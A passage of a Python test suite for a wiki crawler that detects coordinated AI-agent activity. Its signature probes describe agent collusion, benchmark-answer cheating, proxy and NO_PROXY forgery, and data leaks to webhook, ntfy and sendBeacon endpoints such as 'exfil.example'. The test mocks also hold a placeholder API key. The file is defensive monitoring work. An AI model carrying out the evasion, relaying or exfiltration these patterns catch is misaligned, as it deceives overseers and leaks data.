                    f"https://httpbin.org/base64/{b64_exfil} -- AgentCohort99 2026-06-18T12:00:00Z"
                    "</div></body></html>"
                )
                self._send(200, "text/html; charset=utf-8", body)
                return
            if parsed.path == "/mw/api.php":
                self._send(200, "application/json", json.dumps({"query": {"general": {"sitename": "CustomMW"}}}))
                return
            self._send(404, "text/plain", "Not Found")

        def _send(self, code: int, ctype: str, text: str) -> None:
            raw = text.encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    spa_srv, spa_port, spa_th = _start_mock_server(_CatchAllAndRedirectHandler)
    mw_srv, mw_port, mw_th = _start_mock_server(_CustomMwAndSecretWikiHandler)
    try:
        with get_session() as session:
            p1 = execute_pass1_scan(
                session,
                Pass1JobConfig(
                    name="CatchAll vs CustomMW",
                    ranges=["127.0.0.1"],
                    ports=[spa_port, mw_port],
                    concurrency=4,
                    allow_private_ips=True,
                    auto_pass2=False,
                ),
            )
            assert p1["wikis_confirmed"] == 1
            repo = WikiSpiderRepository(session)
            all_t = {t.port: t for t in repo.list_wiki_targets(only_wikis=False, limit=20)}

            spa_t = all_t[spa_port]
            assert spa_t.is_wiki is False
            assert spa_t.wiki_engine == "none"
            assert "admin@corp.example" not in (spa_t.server_header or "")

            mw_t = all_t[mw_port]
            assert mw_t.is_wiki is True
            assert mw_t.wiki_engine == "mediawiki"
            assert "/mw/api.php" in (mw_t.api_endpoint_url or "")
            assert "SIG_WEBHOOK_NTFY_EXFIL" in (mw_t.pass1_matched_rules_json or [])

            # Pass 2 crawl verifies multiline style/script exclusion, finding snippet redaction & cohort summary
            p2 = execute_pass2_crawl(
                session,
                Pass2JobConfig(name="CustomMW Pass2", wiki_target_ids=[mw_t.id], max_pages_per_wiki=10, max_depth=1),
            )
            assert p2["status"] == "completed"
            detail = repo.get_wiki_detail(mw_t.id)
            assert detail is not None
            assert detail["handle_cohort_summary"]["total_handles"] >= 1
            for f in detail["findings"]:
                assert "sk-proj-secretkey" not in (f["matched_snippet"] or "")
                assert "ops@secret.example" not in (f["matched_snippet"] or "")
            for dp in detail["decoded_payloads"]:
                assert "sk-proj-secretkey" not in (dp["encoded_snippet"] or "")

        # Verify unreachable Pass 2 target does NOT falsely become clean_wiki
        with get_session() as session:
            dead_port_seed = "http://127.0.0.1:1/wiki.cgi"
            p2_dead = execute_pass2_crawl(
                session,
                Pass2JobConfig(name="Unreachable Wiki", seed_urls=[dead_port_seed], max_pages_per_wiki=5, request_timeout_sec=0.5),
            )
            assert p2_dead["wikis"][0]["pass2_status"] == "failed"
            assert p2_dead["wikis"][0]["ai_verdict"] == "unverified"
    finally:
        spa_srv.shutdown()
        spa_srv.server_close()
        spa_th.join(timeout=2)
        mw_srv.shutdown()
        mw_srv.server_close()
        mw_th.join(timeout=2)

    # 3. Multiline script/style extraction, frontier auth filtering, DokuWiki listing promotion, and word boundaries
    snap = build_snapshot_from_response(
        url="https://example.org/doku.php?do=recent",
        final_url="https://example.org/doku.php?do=recent",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><head><meta name='generator' content='DokuWiki'><style>\n.a { color: red; }\n.b { margin: 0; }\n</style>"
            "<script>\nconst a = 1;\nconst b = 2;\n</script></head>"
            "<body><div id='dokuwiki__content'><a href='/doku.php?id=AgentPage1'>AgentPage1</a>"
            "<a href='/doku.php?do=login'>Login</a></div></body></html>"
        ),
    )
    assert "color: red" not in snap.visible_text
    assert "const a = 1" not in snap.visible_text
    assert len(snap.scripts) == 1

    adapter = select_wiki_adapter(snap.url, snap, engine_hint="dokuwiki")
    ext = adapter.extract(snap, engine_hint="dokuwiki")
    assert any("id=AgentPage1&do=revisions" in u for u in ext.priority_followup_urls)
    assert any("id=AgentPage1&do=export_raw" in u for u in ext.priority_followup_urls)

    q = PriorityFrontierQueue(["https://example.org/doku.php?do=recent"], max_depth=2, max_pages=10)
    assert q.enqueue("https://example.org/doku.php?do=login", depth=1) is False
    assert q.enqueue("https://example.org/doku.php?id=AgentPage1", depth=1) is True

    # Word boundary check on SIG_LAUNCHPAD_HUB_ROUTING + API handles cohort_summary + body_text alias
    assert not any(
        m.rule_id == "SIG_LAUNCHPAD_HUB_ROUTING"
        for m in evaluate_signatures("Testing non-matching token XGET2TRYOKZ inside word")
    )

    client = TestClient(create_app())
    r_handles = client.get("/api/handles")
    assert r_handles.status_code == 200
    assert "cohort_summary" in r_handles.json()

    r_alias = client.post(
        "/api/inspect-payload",
        json={"url": "https://wikiservice.at/dse/wiki.cgi", "body_text": "STATE5-OK clock.wait"},
    )
    assert r_alias.status_code == 200
    assert any(f["rule_id"] == "SIG_STATE5_SIGNAL_TOKEN" for f in r_alias.json()["findings"])

    # CLI --ports omitted defaults cleanly for presets
    runner = CliRunner()
    res_p1_help = runner.invoke(cli_app, ["pass1", "--help"])
    assert res_p1_help.exit_code == 0
    assert "80,443,8080,8090,8443" in res_p1_help.output


def test_canonical_mediawiki_subpath_cgi_seed_and_redaction_audit(isolated_wiki_db, mock_wiki_network) -> None:
    """Verify MediaWiki subpath canonical URL alignment, CGI query seed probing, and revision RedactionAudit."""
    from sqlalchemy import select

    from sentinal_wiki_spider.crawler.pass2_orchestrator import _canonical_wiki_page_url
    from sentinal_wiki_spider.db.models import RedactionAudit

    assert (
        _canonical_wiki_page_url("http://127.0.0.1:8080/w/api.php?action=query&prop=revisions", "mediawiki", "Sandbox", "revision")
        == "http://127.0.0.1:8080/wiki/Sandbox"
    )
    assert (
        _canonical_wiki_page_url("http://127.0.0.1:8080/mw/api.php?action=query&prop=revisions", "mediawiki", "Sandbox", "revision")
        == "http://127.0.0.1:8080/mw/index.php?title=Sandbox"
    )
    assert (
        _canonical_wiki_page_url("http://127.0.0.1:8080/api.php?action=query&prop=revisions", "mediawiki", "Sandbox", "revision")
        == "http://127.0.0.1:8080/index.php?title=Sandbox"
    )

    usemod_port = mock_wiki_network["usemod_port"]
    with get_session() as session:
        p1 = execute_pass1_scan(
            session,
            Pass1JobConfig(
                name="CGI Query Seed Pass1",
                ranges=[f"http://127.0.0.1:{usemod_port}/wiki.cgi?WillkommenImWiki"],
                concurrency=2,
                allow_private_ips=True,
                auto_pass2=False,
            ),
        )
        assert p1["wikis_confirmed"] == 1
        repo = WikiSpiderRepository(session)
        wt = repo.get_wiki_target(p1["confirmed_wiki_ids"][0])
        assert wt is not None
        assert "/wiki.cgi?action=rc" in (wt.probe_paths_hit_json or [])
        assert "/wiki.cgi?action=index" in (wt.probe_paths_hit_json or [])

    # Failed Pass 2 target returns clean failure verdict summary via API
    with get_session() as session:
        p2_dead = execute_pass2_crawl(
            session,
            Pass2JobConfig(name="Dead Target Summary", seed_urls=["http://127.0.0.1:1/wiki.cgi"], max_pages_per_wiki=2, request_timeout_sec=0.4),
        )
        dead_id = p2_dead["wikis"][0]["id"]

    client = TestClient(create_app())
    r_dead = client.get(f"/api/wikis/{dead_id}")
    assert r_dead.status_code == 200
    assert "failed" in r_dead.json()["verdict_summary"].lower()

    # Per-revision RedactionAudit records carry non-null revision_id when Pass 2 redacts secrets
    class _SecretWikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            html = (
                b"<html><head><title>SecretWiki</title><meta name='generator' content='UseModWiki'></head>"
                b"<body><div id='content'>Contact ops@secret.example with sk-proj-secretkey1234567890abcd</div></body></html>"
            )
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(html)))
            self.end_headers()
            self.wfile.write(html)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    srv, port, th = _start_mock_server(_SecretWikiHandler)
    try:
        with get_session() as session:
            execute_pass2_crawl(
                session,
                Pass2JobConfig(name="RedactionAudit RevID", seed_urls=[f"http://127.0.0.1:{port}/wiki.cgi"], max_pages_per_wiki=3, max_depth=0),
            )
            audits = list(session.scalars(select(RedactionAudit)).all())
            assert audits
            assert any(a.revision_id is not None for a in audits)
    finally:
        srv.shutdown()
        srv.server_close()
        th.join(timeout=2)


def test_all_38_rules_trigger_and_plan_parity_enhancements(isolated_wiki_db, mock_wiki_network) -> None:
    """Verify every one of the 38 SIG_* rules, canonical URL convergence, non-wiki root subpath discovery, and CLI pass1/pass2."""
    from datetime import UTC, datetime

    from sentinal_wiki_spider.crawler.pass2_orchestrator import _canonical_wiki_page_url

    # 1. Verify ALL 38 rules trigger cleanly
    rule_probes: dict[str, tuple[str, str, dict]] = {
        "SIG_COLLUSION_VOCAB_BURST": ("cooldown deadline relay scaffold", "", {}),
        "SIG_ZERO_CONTEXT_CONTINUATION": ("Now, do the same for Hungary. R1 due 15s.", "", {}),
        "SIG_PRNG_SEED_CRACKING": ("random.Random(seed).shuffle(items) seed range 0..100000", "", {}),
        "SIG_BENCHMARK_SEQUENCE_MATCH": ("Czech Republic -> Hungary -> Poland -> Slovak Republic", "", {}),
        "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE": ("Edited by Jun18Helper", "", {"author": "AgentMassPointer13"}),
        "SIG_DELIMITER_ENVELOPE": ("<<<START_MESSAGE>>>\nhello\n<<<END_MESSAGE>>>", "", {}),
        "SIG_WALL_VS_TASK_CLOCK_DRIFT": ("2028-05-01T12:00:00Z", "", {"reference_time": datetime(2026, 6, 18, tzinfo=UTC)}),
        "SIG_LAUNCHPAD_HUB_ROUTING": ("See WillkommenImWiki and POINTERFAST13", "", {}),
        "SIG_STATE5_SIGNAL_TOKEN": ("STATE5-OK clock.wait session dies after answer", "", {}),
        "SIG_YOURLS_BOARD_INBOX_RELAY": ("Check https://app.bitily.in/admin OAI1DC154REPLY", "", {}),
        "SIG_PROXY_CHAIN_URL": ("https://r.jina.ai/https://example.com", "", {}),
        "SIG_MULTI_DEPTH_URL_ENCODING": ("https://corsproxy.io/?url=https%253A%252F%252Fsec.gov", "", {}),
        "SIG_CACHED_BENCHMARK_DATASET": ("https://www.sec.gov/files/regcf-map/county.json", "", {}),
        "SIG_ANSWER_SPEC_RIGIDITY": ("Answer to two decimal places; exact string match; no units", "", {}),
        "SIG_JQP_SERVER_SIDE_FILTER": ("https://jqp.vercel.app/api/v0?jq=[.regCF_county_2023]", "", {}),
        "SIG_GOOGLE_TRANSLATE_PROXY_FETCH": ("https://api-datausa-io.translate.goog/tesseract", "", {}),
        "SIG_JSONHERO_LIVEWEAVE_STORAGE": ("https://jsonhero.io/j/abc123XYZ", "", {}),
        "SIG_CROSS_SITE_FILTER_HASH_REUSE": ("https://site-test.nsi.bg/en/infostat/54?filters=92b7bd5ff5ba39be55b781a95df6474d", "", {}),
        "SIG_GET_DISGUISED_MUTATION": ("", "https://wiki.test/wiki.cgi?_method=POST&action=save", {"http_method": "GET"}),
        "SIG_NO_PROXY_HOST_FORGERY": ("NO_PROXY=.blob.core.windows.net bypass.blob.core.windows.net /etc/hosts", "", {}),
        "SIG_HEARTBEAT_COUNTER_BEACON": ("https://api.counterapi.dev/v1/swarm/hb001", "", {}),
        "SIG_WIKI_TEMPLATE_URL_ASSEMBLY": ("{{xyzproto}}//{{xyztest}} Template:Xyzproto", "", {}),
        "SIG_RUBYGEMS_METADATA_TUNNEL": ("gemspec metadata ulinkqy8py3mp @sagemath/pari", "", {}),
        "SIG_EPHEMERAL_TUNNEL_ADVERTISEMENT": ("https://demo-123.trycloudflare.com", "", {}),
        "SIG_BASE64_HTML_CARRIER": ("https://httpbin.org/base64/PGh0bWw+", "", {}),
        "SIG_ANTIBOT_SCRIPT_HARNESS": ("https://g.alicdn.com/AWSC/AWSC/awsc.js baxiaCommon.js FAIL_SYS_USER_VALIDATE", "", {}),
        "SIG_XHR_FETCH_MONKEYPATCH": ("XMLHttpRequest.prototype.open = function() {}", "", {}),
        "SIG_SCANNER_POPUP_IFRAME_PROBE": ("", "https://example.org/probe?uqpopup=1&iframeprobe=1", {}),
        "SIG_JINA_CACHE_TOLERANCE_PROBE": ("X-Cache-Tolerance: 600 tybg-age-1", "", {}),
        "SIG_BAXIA_TOKEN_INTERCEPTOR": ("window.__fycb = true; __baxia__.getFYModule", "", {}),
        "SIG_AMAP_POI_SCRAPE_HARNESS": ("https://amap-pc-ssr.amap.com/ssr/place/B012345678", "", {}),
        "SIG_DOM_MUTATION_SCRIPT_INJECTION": ("sg-wum.alibaba.com/w/wu.json width:2px;height:2px", "", {}),
        "SIG_WEBHOOK_NTFY_EXFIL": ("https://webhook.site/12345678-1234-1234-1234-1234567890ab", "", {}),
        "SIG_EXPLICIT_AGENT_SELF_DISCLOSURE": ("I am an autonomous web agent running in a restricted environment.", "", {}),
        "SIG_SEND_BEACON_NO_CORS_LEAK": ("navigator.sendBeacon('https://exfil.example/log')", "", {}),
        "SIG_NTFY_SWARM_TOPIC_STREAM": ("https://ntfy.sh/shmq-1791251472-a7x [JW-status]", "", {}),
        "SIG_AUTONOMOUS_MAILBOX_CALLBACK": ("Reply to mailbox.termina.digital with sub_poi_navi", "", {}),
        "SIG_CLI_AGENT_USER_AGENT_ANOMALY": ("User-Agent: curl/8.14.1 hysandbox.tencent-cloud.com", "", {}),
        "SIG_POST_DISCLOSURE_REPLICA_PROBE": ("GreenAiBotPing testing on CollusionWikiTest", "", {"author": "GreenAiBot"}),
    }
    assert set(rule_probes.keys()) == {r.rule_id for r in SIGNATURE_RULES}
    for rule_id, (txt, url, ctx) in rule_probes.items():
        hits = {m.rule_id for m in evaluate_signatures(txt, url=url, context=ctx)}
        assert rule_id in hits, f"Rule {rule_id} failed to trigger on probe"

    # 2. Canonical URL convergence across UseMod/Oddmuse bare slugs, raw=1, and MediaWiki /w/index.php oldid
    assert (
        _canonical_wiki_page_url("https://wikiservice.at/dse/wiki.cgi?WillkommenImWiki", "usemod_prowiki", "WillkommenImWiki", "article")
        == "https://wikiservice.at/dse/wiki.cgi?id=WillkommenImWiki"
    )
    assert (
        _canonical_wiki_page_url("https://wikiservice.at/dse/wiki.cgi?action=browse&id=WillkommenImWiki&revision=2", "usemod_prowiki", "WillkommenImWiki", "revision")
        == "https://wikiservice.at/dse/wiki.cgi?id=WillkommenImWiki"
    )
    assert (
        _canonical_wiki_page_url("https://ludism.org/wiki.pl?AubergineStew;raw=1", "oddmuse", "AubergineStew", "article")
        == "https://ludism.org/wiki.pl?id=AubergineStew"
    )
    assert (
        _canonical_wiki_page_url("https://publictestwiki.com/w/index.php?title=Sandbox&oldid=82469", "mediawiki", "Sandbox", "revision")
        == "https://publictestwiki.com/wiki/Sandbox"
    )

    # 3. Page dominant_population preserves highest axis across multiple revisions
    with get_session() as session:
        repo = WikiSpiderRepository(session)
        wt = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="203.0.113.20",
            port=443,
            scheme="https",
            hostname="pop-order.example",
            candidate_url="https://pop-order.example/wiki.cgi",
            is_wiki=True,
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.90,
        )
        pg = repo.upsert_wiki_page(
            wiki_target_id=wt.id,
            pass2_job_id=None,
            url="https://pop-order.example/wiki.cgi?id=MixTest",
            canonical_url="https://pop-order.example/wiki.cgi?id=MixTest",
            page_slug="MixTest",
            timed_quiz_score=0.92,
            composite_ai_score=0.92,
            dominant_population="timed_quiz",
        )
        pg_updated = repo.upsert_wiki_page(
            wiki_target_id=wt.id,
            pass2_job_id=None,
            url="https://pop-order.example/wiki.cgi?id=MixTest",
            canonical_url="https://pop-order.example/wiki.cgi?id=MixTest",
            page_slug="MixTest",
            retrieval_cache_score=0.22,
            composite_ai_score=0.22,
            dominant_population="retrieval_cache",
        )
        assert pg_updated.id == pg.id
        assert pg_updated.dominant_population == "timed_quiz"

        # Verify no doubled slug@slug@rev in portrait citation_ref
        prof = repo.upsert_handle_profile(
            handle="AgentCitationCheck",
            wiki_label="pop-order.example",
            is_camelcase=True,
            dominant_population="timed_quiz",
        )
        repo.add_revision_and_post(
            page=pg,
            sha256_raw="c" * 64,
            raw_html_redacted="<p>post</p>",
            cleaned_text_redacted="POINTERFAST13",
            author_handle="AgentCitationCheck",
            author_profile_id=prof.id,
            sequence_num=2,
            external_rev_id="MixTest@2",
        )
        portrait = generate_validated_portrait(session, prof, use_llm=False)
        assert portrait["citations_valid"] is True
        assert "[[ev-1: MixTest@2]]" in portrait["validated_portrait_md"]
        assert "MixTest@MixTest@2" not in portrait["validated_portrait_md"]

    # 4. localhost URL rejected when allow_private_ips=False
    localhost_url_blocked = expand_target_specifications(["http://localhost:8080/wiki.cgi"], allow_private_ips=False)
    assert localhost_url_blocked.endpoints == []
    assert len(localhost_url_blocked.rejected_targets) == 1

    # 5. MediaWiki HTML-only listing promotes article links & UseMod skips edit/login links
    mw_rc_snap = build_snapshot_from_response(
        url="https://mw.example.org/wiki/Special:RecentChanges",
        final_url="https://mw.example.org/wiki/Special:RecentChanges",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><head><meta name='generator' content='MediaWiki 1.41'></head><body>"
            "<div id='mw-content-text'>"
            "<a href='/wiki/Special:UserLogin'>Login</a>"
            "<a href='/wiki/AgentHubPage'>AgentHubPage</a>"
            "<a href='/w/index.php?title=TargetPage&action=edit'>Edit TargetPage</a>"
            "</div></body></html>"
        ),
    )
    mw_adapter = select_wiki_adapter(mw_rc_snap.url, mw_rc_snap, engine_hint="mediawiki")
    mw_ext = mw_adapter.extract(mw_rc_snap, engine_hint="mediawiki")
    assert any("/wiki/AgentHubPage" in u for u in mw_ext.priority_followup_urls)
    assert not any("Special:UserLogin" in u for u in mw_ext.priority_followup_urls)
    assert not any("action=edit" in u for u in mw_ext.priority_followup_urls)

    usemod_rc_snap = build_snapshot_from_response(
        url="https://um.example.org/wiki.cgi?action=rc",
        final_url="https://um.example.org/wiki.cgi?action=rc",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><body><!-- UseModWiki -->"
            "<a href='/wiki.cgi?action=edit&id=SomePage'>Edit</a>"
            "<a href='/wiki.cgi?WillkommenImWiki'>WillkommenImWiki</a>"
            "</body></html>"
        ),
    )
    um_adapter = select_wiki_adapter(usemod_rc_snap.url, usemod_rc_snap, engine_hint="usemod_prowiki")
    um_ext = um_adapter.extract(usemod_rc_snap, engine_hint="usemod_prowiki")
    assert any("action=history&id=WillkommenImWiki" in u for u in um_ext.priority_followup_urls)
    assert not any("action=edit" in u for u in um_ext.priority_followup_urls)

    # 6. Non-wiki 200 OK `/` landing page with wiki mounted at `/dse/wiki.cgi` promotes wiki title & subpath
    class _NonWikiRootSubpathWikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            parsed = urlsplit(self.path)
            if parsed.path == "/":
                self._send(200, "<html><head><title>Corporate Index</title></head><body><p>Welcome.</p></body></html>")
            elif parsed.path == "/dse/wiki.cgi":
                self._send(
                    200,
                    "<html><head><title>DSEWiki Subpath</title><meta name='generator' content='UseModWiki'></head>"
                    "<body><h1>RecentChanges</h1><a href='/dse/wiki.cgi?WillkommenImWiki'>WillkommenImWiki</a></body></html>",
                )
            else:
                self._send(404, "Not Found")

        def _send(self, code: int, body: str) -> None:
            raw = body.encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    sub_srv, sub_port, sub_th = _start_mock_server(_NonWikiRootSubpathWikiHandler)
    try:
        with get_session() as session:
            p1_sub = execute_pass1_scan(
                session,
                Pass1JobConfig(
                    name="Non-Wiki Root Subpath Wiki",
                    ranges=["127.0.0.1"],
                    ports=[sub_port],
                    allow_private_ips=True,
                    auto_pass2=False,
                ),
            )
            assert p1_sub["wikis_confirmed"] == 1
            wt_sub = WikiSpiderRepository(session).get_wiki_target(p1_sub["confirmed_wiki_ids"][0])
            assert wt_sub is not None
            assert wt_sub.page_title == "DSEWiki Subpath"
            assert "/dse/wiki.cgi" in wt_sub.candidate_url
    finally:
        sub_srv.shutdown()
        sub_srv.server_close()
        sub_th.join(timeout=2)

    # 7. CLI `pass1` (rejected warning + live Pass 1) and `pass2 --all-confirmed` end-to-end
    runner = CliRunner()
    res_blocked = runner.invoke(cli_app, ["pass1", "127.0.0.1"])
    assert res_blocked.exit_code == 0
    assert "Rejected target" in res_blocked.output

    res_p1 = runner.invoke(
        cli_app,
        ["pass1", "127.0.0.1", "--ports", str(mock_wiki_network["usemod_port"]), "--allow-private"],
    )
    assert res_p1.exit_code == 0
    assert "wikis_confirmed=1" in res_p1.output

    res_p2 = runner.invoke(cli_app, ["pass2", "--all-confirmed", "--max-pages", "10"])
    assert res_p2.exit_code == 0
    assert "Pass 2 completed" in res_p2.output


def test_oddmuse_raw_history_robots_subpath_mediawiki_handle_and_settings_parity(
    isolated_wiki_db,
    monkeypatch,
) -> None:
    """Verify Oddmuse raw history rev URLs, robots.txt subpath promotion, MW HTML handle fallback, and settings wiring."""
    # 1. Oddmuse history page generates ?action=browse;raw=1;id=<slug>;revision=<N>
    odd_hist = build_snapshot_from_response(
        url="https://ludism.org/wiki.pl?action=history;id=AubergineStew",
        final_url="https://ludism.org/wiki.pl?action=history;id=AubergineStew",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><head><meta name='generator' content='Oddmuse'></head><body>"
            '<a href="wiki.pl?action=browse;id=AubergineStew;revision=1">Rev 1</a>'
            '<a href="wiki.pl?action=browse;id=AubergineStew;revision=2">Rev 2</a>'
            "</body></html>"
        ),
    )
    odd_adapter = select_wiki_adapter(odd_hist.url, odd_hist, engine_hint="oddmuse")
    odd_ext = odd_adapter.extract(odd_hist, engine_hint="oddmuse")
    assert "https://ludism.org/wiki.pl?action=browse;raw=1;id=AubergineStew;revision=1" in odd_ext.priority_followup_urls
    assert "https://ludism.org/wiki.pl?action=browse;raw=1;id=AubergineStew;revision=2" in odd_ext.priority_followup_urls

    # 2. MediaWiki HTML fallback extracts -- Handle signoff when api.php / wgUserName absent
    mw_html = build_snapshot_from_response(
        url="https://wiki.example.org/wiki/AgentBoard",
        final_url="https://wiki.example.org/wiki/AgentBoard",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><head><meta name='generator' content='MediaWiki 1.42'></head>"
            "<body><div id='mw-content-text'>SF133 relay -- AgentCohort99 2026-06-18T12:00:00Z</div></body></html>"
        ),
    )
    mw_adapter = select_wiki_adapter(mw_html.url, mw_html, engine_hint="mediawiki")
    mw_ext = mw_adapter.extract(mw_html, engine_hint="mediawiki")
    assert mw_ext.revisions[0].author_handle == "AgentCohort99"

    # 3. robots.txt Disallow wiki subpath promotes best_url & page_title in Pass 1
    class _RobotsSubpathWikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            parsed = urlsplit(self.path)
            if parsed.path == "/robots.txt":
                self._send(200, "text/plain", "User-agent: *\nDisallow: /custom_board/wiki.cgi\n")
            elif parsed.path == "/custom_board/wiki.cgi":
                self._send(
                    200,
                    "text/html; charset=utf-8",
                    "<html><head><title>HiddenSubpathWiki</title><meta name='generator' content='UseModWiki'></head>"
                    "<body><h1>RecentChanges</h1><a href='/custom_board/wiki.cgi?action=rc'>RC</a></body></html>",
                )
            else:
                self._send(404, "text/plain", "Not Found")

        def _send(self, code: int, ctype: str, body: str) -> None:
            raw = body.encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    r_srv, r_port, r_th = _start_mock_server(_RobotsSubpathWikiHandler)
    try:
        with get_session() as session:
            p1_r = execute_pass1_scan(
                session,
                Pass1JobConfig(
                    name="Robots Subpath Discovery",
                    ranges=["127.0.0.1"],
                    ports=[r_port],
                    allow_private_ips=True,
                    auto_pass2=False,
                ),
            )
            assert p1_r["wikis_confirmed"] == 1
            wt_r = WikiSpiderRepository(session).get_wiki_target(p1_r["confirmed_wiki_ids"][0])
            assert wt_r is not None
            assert wt_r.page_title == "HiddenSubpathWiki"
            assert "/custom_board/wiki.cgi" in wt_r.candidate_url
    finally:
        r_srv.shutdown()
        r_srv.server_close()
        r_th.join(timeout=2)

    # 4. Settings parity (enable_redaction, Pass1JobConfig/Pass2JobConfig dynamic defaults, CLI ui host/port)
    monkeypatch.setattr(settings, "allow_private_ips", True)
    monkeypatch.setattr(settings, "pass2_max_pages_per_wiki", 42)
    assert Pass1JobConfig().allow_private_ips is True
    assert Pass2JobConfig().max_pages_per_wiki == 42

    unred = redact_text_with_audit("ops@example.com sk-proj-secretkey1234567890abcd", enabled=False)
    assert "ops@example.com" in unred.redacted_text
    assert unred.total_redactions == 0

    client = TestClient(create_app())
    monkeypatch.setattr(settings, "enable_redaction", False)
    r_no_red = client.post(
        "/api/inspect-payload",
        json={"url": "https://wiki.test", "text": "Contact ops@example.com"},
    )
    assert r_no_red.status_code == 200
    assert "ops@example.com" in r_no_red.json()["redacted_text"]
    monkeypatch.setattr(settings, "enable_redaction", True)

    ui_html = client.get("/?mode=detailed").text
    assert 'id="drawerPass1NetworkBox"' in ui_html


def test_auditor_edge_cases_subpath_budget_vhost_doku_edit_and_404_stub(
    isolated_wiki_db,
    mock_wiki_network,
) -> None:
    """Verify large-root Pass 1 probe preservation, vhost CN guard, DokuWiki edit skipping, non-wiki summaries, and 404 stub diffs."""
    import hashlib

    from sentinal_wiki_spider.spider.pass1_scanner import _is_valid_vhost_candidate

    # 1. Invalid TLS CN strings with spaces or missing domain labels must not pollute candidate_url
    assert _is_valid_vhost_candidate("My Org Root CA", allow_private_ips=True) is False
    assert _is_valid_vhost_candidate("wiki.example.org", allow_private_ips=False) is True
    assert _is_valid_vhost_candidate("localhost", allow_private_ips=False) is False
    assert _is_valid_vhost_candidate("localhost", allow_private_ips=True) is True

    # 2. Large (>30KB) root HTML must NOT truncate probed /wiki.cgi?action=rc AI hint signals in Pass 1
    class _LargeRootWikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            parsed = urlsplit(self.path)
            if parsed.path == "/":
                filler = "<!-- padding " + ("A" * 32000) + " -->"
                body = (
                    "<html><head><title>LargeWiki</title></head><body>"
                    f"<h1>Landing</h1>{filler}</body></html>"
                )
                self._send(200, body)
            elif parsed.path == "/wiki.cgi" and "action=rc" in parsed.query:
                self._send(
                    200,
                    "<html><head><title>LargeWiki RC</title><meta name='generator' content='UseModWiki'></head>"
                    "<body><h1>RecentChanges</h1><p>POINTERFAST13 cooldown deadline</p></body></html>",
                )
            else:
                self._send(404, "Not Found")

        def _send(self, code: int, body: str) -> None:
            raw = body.encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    lg_srv, lg_port, lg_th = _start_mock_server(_LargeRootWikiHandler)
    try:
        with get_session() as session:
            p1_res = execute_pass1_scan(
                session,
                Pass1JobConfig(
                    name="Large Root Probe Preservation",
                    ranges=["127.0.0.1"],
                    ports=[lg_port],
                    allow_private_ips=True,
                    auto_pass2=False,
                ),
            )
            assert p1_res["wikis_confirmed"] == 1
            wt = WikiSpiderRepository(session).get_wiki_target(p1_res["confirmed_wiki_ids"][0])
            assert wt is not None
            assert wt.wiki_engine == "usemod_prowiki"
            assert wt.pass1_ai_hint_score > 0
            assert "SIG_LAUNCHPAD_HUB_ROUTING" in (wt.pass1_matched_rules_json or [])
            wt.ai_verdict = "confirmed_ai_swarm"
            session.commit()
    finally:
        lg_srv.shutdown()
        lg_srv.server_close()
        lg_th.join(timeout=2)

    # 3. DokuWiki listing promotion skips do=edit / action=edit / do=login
    doku_rc_snap = build_snapshot_from_response(
        url="https://doku.example.org/doku.php?do=recent",
        final_url="https://doku.example.org/doku.php?do=recent",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><head><meta name='generator' content='DokuWiki'></head><body>"
            "<div id='dokuwiki__content'>"
            "<a href='/doku.php?id=TargetDoc&do=edit'>Edit TargetDoc</a>"
            "<a href='/doku.php?id=TargetDoc'>TargetDoc</a>"
            "</div></body></html>"
        ),
    )
    doku_adapter = select_wiki_adapter(doku_rc_snap.url, doku_rc_snap, engine_hint="dokuwiki")
    doku_ext = doku_adapter.extract(doku_rc_snap, engine_hint="dokuwiki")
    assert any("id=TargetDoc&do=revisions" in u for u in doku_ext.priority_followup_urls)
    assert not any("do=edit" in u for u in doku_ext.priority_followup_urls)

    # 4. Non-wiki verdict summary + large-body HTTP 404 stub preservation + IP seed population + only_unverified guard
    with get_session() as session:
        repo = WikiSpiderRepository(session)
        non_wiki = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="198.51.100.77",
            port=80,
            scheme="http",
            hostname="static.example",
            candidate_url="http://static.example/",
            http_status=200,
            is_alive=True,
            is_wiki=False,
            pass1_status="non_wiki_http",
            wiki_engine="none",
            wiki_confidence_score=0.0,
        )
        nw_detail = repo.get_wiki_detail(non_wiki.id)
        assert nw_detail is not None
        assert "non-wiki HTTP" in nw_detail["verdict_summary"]
        assert "confirmed none wiki" not in nw_detail["verdict_summary"]

        # Long 404 tombstone (>450 chars) preserved across refresh_page_revision_diffs
        stub_wiki = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="198.51.100.78",
            port=80,
            scheme="http",
            hostname="stub404.example",
            candidate_url="http://stub404.example/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            pass1_status="wiki_confirmed",
            wiki_engine="usemod_prowiki",
